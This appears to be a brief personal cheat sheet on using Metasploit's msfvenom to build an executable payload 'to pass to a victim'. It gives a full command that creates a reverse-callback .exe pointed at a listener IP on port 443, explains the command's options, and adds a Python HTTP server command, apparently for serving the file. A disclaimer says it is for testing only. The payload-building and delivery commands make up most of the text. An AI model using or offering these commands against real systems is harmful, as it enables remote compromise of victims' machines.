metasploit



msfvenom is used to create a payload and pass it to a victim

msfvenom -p path/to/payload LHOST=192.168.8.113 LPORT=443 EXITFUNC=thread -f exe filename.exe

-p specifies what payload to use (you must make)

LHOST= hostmachine ip address 
LPORT= Local machine port to use (for tcp (443))
EXITFUNC=thread
-f creates an file
exe
filename.exe

There is no social enginnering involved in this, just testing purposes



sudo python3 -m http.server 80